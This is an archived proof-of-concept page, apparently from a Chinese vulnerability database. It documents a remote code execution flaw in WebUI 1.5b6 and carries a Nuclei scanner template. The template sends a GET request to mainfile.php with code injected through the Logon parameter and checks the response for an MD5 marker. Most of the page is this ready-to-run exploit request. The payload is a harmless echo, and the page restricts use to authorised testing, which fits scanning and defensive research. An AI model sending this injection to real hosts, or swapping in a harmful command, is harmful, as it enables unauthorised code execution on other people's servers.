---
title: 'webui-rce: WebUI 1.5b6 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WebUI
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/webui-rce.yaml
biupoc_url: https://poc.biu.life/ti/uQiWwk-8cehSxl8Gd7rJ0ciGhT8itZumnr8THDdpTONyfgE-jD5HTBmtW2iRo0Q2ySgOaNDR_Nlbdu6FmVg8MNcG4QehKg
references:
- https://www.exploit-db.com/exploits/36821
- https://www.nmmapper.com/st/exploitdetails/36821/36123/webui-15b6-remote-code-execution/
- https://www.uedbox.com/exploits/83452/
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/n0tr00t/Beehive/blob/master/pocdb.json
---

# webui-rce: WebUI 1.5b6 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uQiWwk-8cehSxl8Gd7rJ0ciGhT8itZumnr8THDdpTONyfgE-jD5HTBmtW2iRo0Q2ySgOaNDR_Nlbdu6FmVg8MNcG4QehKg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WebUI
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WebUI 1.5b6 is vulnerable to remote code execution because the 'mainfile.php' endpoint allows remote attackersto execute arbitrary code via the 'Logon' parameter.

## PoC

```yaml
id: webui-rce

info:
  name: WebUI 1.5b6 - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: WebUI 1.5b6 is vulnerable to remote code execution because the 'mainfile.php' endpoint allows remote attackersto execute arbitrary code via the 'Logon' parameter.
  reference:
    - https://www.exploit-db.com/exploits/36821
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: webui,rce,edb,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/mainfile.php?username=test&password=testpoc&_login=1&Logon=%27%3Becho%20md5(TestPoc)%3B%27'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "c5b3d7397a90f42d222f7ed9408c0dc6"
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c2607a103b71aba735b082bf1be62ff391960f1685e13b82e10d3691c2a7920c022100f994b4246a676fcc6db9900f87fc11885041e589c25c5e900bd14133460f33aa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_webui-rce-webui-1-5b6-remote-code-execution.yaml`](../../pocs/2025/2025_webui-rce-webui-1-5b6-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/webui-rce.yaml
- https://www.exploit-db.com/exploits/36821
- https://www.nmmapper.com/st/exploitdetails/36821/36123/webui-15b6-remote-code-execution/
- https://www.uedbox.com/exploits/83452/
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/n0tr00t/Beehive/blob/master/pocdb.json
